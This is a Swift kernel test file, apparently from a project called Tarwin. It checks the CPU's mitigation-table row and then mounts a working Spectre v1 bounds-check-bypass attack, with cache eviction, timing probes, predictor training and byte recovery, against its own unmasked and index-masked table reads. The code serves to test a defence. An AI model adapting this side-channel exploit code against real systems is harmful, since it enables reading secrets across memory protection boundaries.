// The speculative-execution suite of Tarwin.md section 34.1 for the CPU model
// it runs on: the model is looked up in the train's mitigation table
// (section 25.8), and a bounds-check-bypass attack is made against a table
// read with and without the kernel's index mask.  The image links the real
// TarwinSecurity module, compiled freestanding as Embedded Swift without
// allocation.  Each line written is evidence of one outcome that was
// observed; a case whose outcome differs writes `FAIL` and fails the run,
// and a case the machine cannot show writes `not-run` with the reason.
import TarwinSecurity

@_extern(c, "probe_write")
func write(_ text: UnsafePointer<UInt8>)

@_extern(c, "probe_identify")
func identify(_ leaf: UInt32, _ subleaf: UInt32, _ registers: UnsafeMutablePointer<UInt32>)

/// Remove one cache line from every cache level.
@_extern(c, "probe_evict")
func evict(_ line: UnsafeRawPointer)

/// Time-stamp ticks one load of the line takes.
@_extern(c, "probe_time_load")
func timeLoad(_ line: UnsafeRawPointer) -> UInt64

/// Consumes a value, so the call that produced it cannot be dropped as
/// having no effect.
@_extern(c, "probe_keep")
func keep(_ value: UInt64)

/// An address of the attack's memory: 0 the reload array, 1 the victim's
/// page, 2 the secret's page.
@_extern(c, "probe_place")
func place(_ index: UInt64) -> UnsafeMutablePointer<UInt8>

// MARK: - Reporting

struct Line {
  var bytes = InlineArray<160, UInt8>(repeating: 0)
  var count = 0

  mutating func text(_ value: StaticString) {
    var index = 0
    while index < value.utf8CodeUnitCount, count < 158 {
      bytes[count] = value.utf8Start[index]
      count += 1
      index += 1
    }
  }

  mutating func number(_ value: UInt64, radix: UInt64 = 10) {
    var digits = InlineArray<20, UInt8>(repeating: 0)
    var used = 0
    var rest = value
    repeat {
      let digit = UInt8(truncatingIfNeeded: rest % radix)
      digits[used] = digit < 10 ? 0x30 + digit : 0x61 + digit - 10
      used += 1
      rest /= radix
    } while rest != 0
    while used > 0, count < 158 {
      used -= 1
      bytes[count] = digits[used]
      count += 1
    }
  }

  mutating func send() {
    bytes[count] = 0x0a
    bytes[count + 1] = 0
    var copy = bytes
    withUnsafePointer(to: &copy) { pointer in
      pointer.withMemoryRebound(to: UInt8.self, capacity: 160) { write($0) }
    }
  }
}

// MARK: - The victim

/// The table the victim reads: sixteen entries after a bound that sits on a
/// cache line of its own, so the attacker can make the bounds check slow to
/// resolve.  No entry's value is a byte of the secret.
enum Victim {
  static var entries: UInt { 16 }
  static var bound: UnsafeMutablePointer<UInt> {
    UnsafeMutableRawPointer(place(1)).assumingMemoryBound(to: UInt.self)
  }
  static var table: UnsafeMutablePointer<UInt8> { place(1) + 2048 }
  static var reload: UnsafeMutablePointer<UInt8> { place(0) }
  static var secret: UnsafeMutablePointer<UInt8> { place(2) + 64 }
  static var secretBytes: Int { 16 }
}

typealias TableRead = (UnsafePointer<UInt>, UnsafePointer<UInt8>, UnsafePointer<UInt8>, UInt)
  -> UInt8

/// A bounds-checked table read whose value selects a second load, with the
/// index used as the caller gave it.  This is the code section 25.8 forbids.
@inline(never)
func readUnmasked(
  _ bound: UnsafePointer<UInt>, _ table: UnsafePointer<UInt8>, _ reload: UnsafePointer<UInt8>,
  _ index: UInt
) -> UInt8 {
  let limit = bound.pointee
  guard index < limit else { return 0 }
  let value = table[Int(bitPattern: index)]
  return reload[Int(value) << 12]
}

/// The same read made the way the kernel makes it.
@inline(never)
func readMasked(
  _ bound: UnsafePointer<UInt>, _ table: UnsafePointer<UInt8>, _ reload: UnsafePointer<UInt8>,
  _ index: UInt
) -> UInt8 {
  let limit = bound.pointee
  guard index < limit else { return 0 }
  let value = table[Int(bitPattern: speculationSafeIndex(index, bound: limit))]
  return reload[Int(value) << 12]
}

// MARK: - The attack

/// The load time that separates a cached line from an evicted one, or nil
/// when this machine's counter cannot tell them apart.
func cacheTimingThreshold() -> UInt64? {
  let line = UnsafeRawPointer(Victim.reload)
  func median(evicted: Bool) -> UInt64 {
    var samples = InlineArray<65, UInt64>(repeating: 0)
    var taken = 0
    while taken < 65 {
      if evicted { evict(line) } else { _ = timeLoad(line) }
      let sample = timeLoad(line)
      var slot = taken
      while slot > 0, samples[slot - 1] > sample {
        samples[slot] = samples[slot - 1]
        slot -= 1
      }
      samples[slot] = sample
      taken += 1
    }
    return samples[32]
  }
  let cached = median(evicted: false)
  let missed = median(evicted: true)
  guard missed >= cached &* 2, missed &- cached >= 40 else { return nil }
  return cached + (missed - cached) / 2
}

/// One burst of the attack: the reload array is evicted, the victim's
/// bounds check is trained with an index it admits and then given `outside`
/// while its bound is out of the cache, and every reload line that loads
/// fast, other than the one the trained reads touched architecturally, is
/// counted in `hits`.
func attackBurst(
  _ read: TableRead, outside: UInt, training: UInt, threshold: UInt64,
  hits: inout InlineArray<256, UInt32>
) {
  let bound = UnsafePointer(Victim.bound)
  let table = UnsafePointer(Victim.table)
  let reload = UnsafePointer(Victim.reload)
  var value = 0
  while value < 256 {
    evict(reload + (value << 12))
    value += 1
  }
  var round: UInt = 30
  while round > 0 {
    round -= 1
    evict(bound)
    // Five admitted indices, then the refused one, chosen without a
    // branch so the only history the predictor has is the victim's.
    var select = ((round % 6) &- 1) & ~0xffff
    select |= select >> 16
    keep(UInt64(read(bound, table, reload, training ^ (select & (outside ^ training)))))
  }
  let trained = Int(table[Int(training)])
  var probe = 0
  while probe < 256 {
    // A scattered order, so no prefetcher follows the probe.
    let candidate = (probe &* 167 &+ 13) & 255
    if candidate != trained, timeLoad(reload + (candidate << 12)) <= threshold {
      hits[candidate] += 1
    }
    probe += 1
  }
}

/// Reload lines that load fast when nothing out of range is read: lines the
/// machine keeps cached for its own reasons, which say nothing about a
/// secret.  They are found with the same bursts the attack makes, every
/// index admitted.
func quietLines(threshold: UInt64) -> InlineArray<256, Bool> {
  var hits = InlineArray<256, UInt32>(repeating: 0)
  var burst: UInt = 0
  while burst < 64 {
    let training = burst % Victim.entries
    attackBurst(readUnmasked, outside: training, training: training, threshold: threshold, hits: &hits)
    burst += 1
  }
  var noisy = InlineArray<256, Bool>(repeating: false)
  var candidate = 0
  while candidate < 256 {
    noisy[candidate] = hits[candidate] > 2
    candidate += 1
  }
  return noisy
}

/// One attempt to learn the byte at `target`, an address the victim's bounds
/// check refuses.  Returns the byte value the cache showed, or nil when no
/// value stood out of the lines that are quiet without the attack.
func stealByte(
  _ read: TableRead, at target: UnsafePointer<UInt8>, threshold: UInt64,
  noisy: InlineArray<256, Bool>
) -> UInt8? {
  let outside = UInt(bitPattern: target) &- UInt(bitPattern: UnsafePointer(Victim.table))
  var scores = InlineArray<256, UInt32>(repeating: 0)
  var attempt: UInt = 0
  while attempt < 400 {
    attackBurst(
      read, outside: outside, training: attempt % Victim.entries, threshold: threshold,
      hits: &scores)
    attempt += 1
    var best = -1
    var bestScore: UInt32 = 0
    var runnerUp: UInt32 = 0
    var candidate = 0
    while candidate < 256 {
      if !noisy[candidate] {
        if scores[candidate] > bestScore {
          runnerUp = bestScore
          bestScore = scores[candidate]
          best = candidate
        } else if scores[candidate] > runnerUp {
          runnerUp = scores[candidate]
        }
      }
      candidate += 1
    }
    if best >= 0, bestScore >= 2 &* runnerUp &+ 5 { return UInt8(best) }
  }
  return nil
}

/// What one measurement found: how many secret bytes the attacker read
/// through the unmasked read and through the masked one.
struct Measurement {
  var exposed: UInt64 = 0
  var kept: UInt64 = 0
}

/// Attacks every secret byte through both reads, one right after the other,
/// so the two see the same machine: the same load from whatever else runs
/// on it and the same lines it keeps hot.
func measure(threshold: UInt64) -> Measurement {
  let noisy = quietLines(threshold: threshold)
  var found = Measurement()
  var index = 0
  while index < Victim.secretBytes {
    let target = UnsafePointer(Victim.secret + index)
    if stealByte(readUnmasked, at: target, threshold: threshold, noisy: noisy) == target.pointee {
      found.exposed += 1
    }
    // A leak repeats; a line some other work left hot does not.  The
    // masked read counts as leaking a byte it gives up twice running.
    if stealByte(readMasked, at: target, threshold: threshold, noisy: noisy) == target.pointee,
      stealByte(readMasked, at: target, threshold: threshold, noisy: noisy) == target.pointee
    {
      found.kept += 1
    }
    index += 1
  }
  return found
}

// MARK: - The CPU model

func processorIdentity() -> CpuModelIdentifier {
  var registers = InlineArray<4, UInt32>(repeating: 0)
  func read(_ leaf: UInt32) {
    withUnsafeMutablePointer(to: &registers) { pointer in
      pointer.withMemoryRebound(to: UInt32.self, capacity: 4) { identify(leaf, 0, $0) }
    }
  }
  read(0)
  let vendor = registers[1]
  read(1)
  let signature = registers[0]
  let baseFamily = (signature >> 8) & 0xf
  let baseModel = (signature >> 4) & 0xf
  let family = baseFamily == 0xf ? baseFamily + ((signature >> 20) & 0xff) : baseFamily
  let model =
    baseFamily == 6 || baseFamily == 0xf ? ((signature >> 16) & 0xf) << 4 | baseModel : baseModel
  return .x64(vendor: vendor, family: family, model: model, stepping: signature & 0xf)
}

@_cdecl("probe_main")
public func probeMain() -> UInt64 {
  var failures: UInt64 = 0
  let train: UInt32 = 1
  let identity = processorIdentity()
  guard case let .x64(vendor, family, model, stepping) = identity else { return 1 }

  // The row the kernel would apply to this CPU, and the machine-wide
  // admission of section 25.8 made for it.
  let table = seedMitigationTable(train: train)
  var line = Line()
  guard let row = table.model(for: identity, runningTrain: train) else {
    line.text("FAIL speculation-model mitigation-row no row for vendor 0x")
    line.number(UInt64(vendor), radix: 16)
    line.text(" family ")
    line.number(UInt64(family))
    line.text(" model ")
    line.number(UInt64(model))
    line.send()
    return 1
  }
  line.text("speculation-model\tmitigation-row\tvendor 0x")
  line.number(UInt64(vendor), radix: 16)
  line.text(" family ")
  line.number(UInt64(family))
  line.text(" model ")
  line.number(UInt64(model))
  line.text(" stepping ")
  line.number(UInt64(stepping))
  line.text(" requires 0x")
  line.number(row.required.rawValue, radix: 16)
  line.send()

  var everything = row.required.union(.userIndexMasking)
  if row.vulnerableToSiblingLeak { everything.insert(.coreScheduling) }
  func admitted(_ active: SpeculativeMitigations) -> Bool {
    var cpu = CpuSpeculationState(identifier: identity, active: active)
    return withUnsafePointer(to: &cpu) { pointer in
      bootSpeculationAdmission(
        .x64, table: table, runningTrain: train,
        cpus: UnsafeBufferPointer(start: pointer, count: 1)) != nil
    }
  }
  line = Line()
  if admitted(everything), !admitted(everything.subtracting(.userIndexMasking)) {
    line.text("speculation-model\tadmission\trefused without index masking")
  } else {
    line.text("FAIL speculation-model admission")
    failures += 1
  }
  line.send()

  // The attack's memory: every reload page is written with contents no
  // other page has, so each has storage of its own even under a host that
  // merges identical pages; the table holds values that are not secret
  // bytes, and the secret lies outside the table.
  var page = 0
  while page < 256 {
    Victim.reload[page << 12] = 1
    Victim.reload[(page << 12) + 64] = UInt8(page)
    page += 1
  }
  Victim.bound.pointee = Victim.entries
  var entry = 0
  while entry < Int(Victim.entries) {
    Victim.table[entry] = UInt8(entry + 1)
    entry += 1
  }
  var secretIndex = 0
  while secretIndex < Victim.secretBytes {
    // Sixteen distinct values above every table entry.
    Victim.secret[secretIndex] = UInt8(0x41 + secretIndex * 7)
    secretIndex += 1
  }

  guard let threshold = cacheTimingThreshold() else {
    line = Line()
    line.text("not-run\tspeculation-index-masking\tmasked-bounds-check\t")
    line.text("this machine's counter does not separate cached from evicted loads")
    line.send()
    return failures
  }

  // The control: the unmasked read must give the secret up, or a masked
  // read that gives nothing says nothing.  A machine busy with other work
  // can drown the cache signal for a while, so the measurement is made up
  // to four times; a masked read that leaks in any of them fails the run.
  var found = Measurement()
  var measurement = 0
  while measurement < 4 {
    found = measure(threshold: threshold)
    if found.kept != 0 || found.exposed * 4 >= UInt64(Victim.secretBytes) * 3 { break }
    measurement += 1
  }
  line = Line()
  if found.kept != 0 {
    line.text("FAIL speculation-index-masking masked-bounds-check ")
    line.number(found.kept)
    line.text(" secret bytes recovered")
    line.send()
    return failures + 1
  }
  guard found.exposed * 4 >= UInt64(Victim.secretBytes) * 3 else {
    line.text("not-run\tspeculation-index-masking\tmasked-bounds-check\tthe unmasked read gave up ")
    line.number(found.exposed)
    line.text(" of ")
    line.number(UInt64(Victim.secretBytes))
    line.text(" bytes; the attack is not observable on this machine")
    line.send()
    return failures
  }
  line.text("speculation-index-masking\tunmasked-bounds-check\t")
  line.number(found.exposed)
  line.text(" of ")
  line.number(UInt64(Victim.secretBytes))
  line.text(" secret bytes recovered")
  line.send()
  line = Line()
  line.text("speculation-index-masking\tmasked-bounds-check\tno secret byte recovered")
  line.send()
  return failures
}
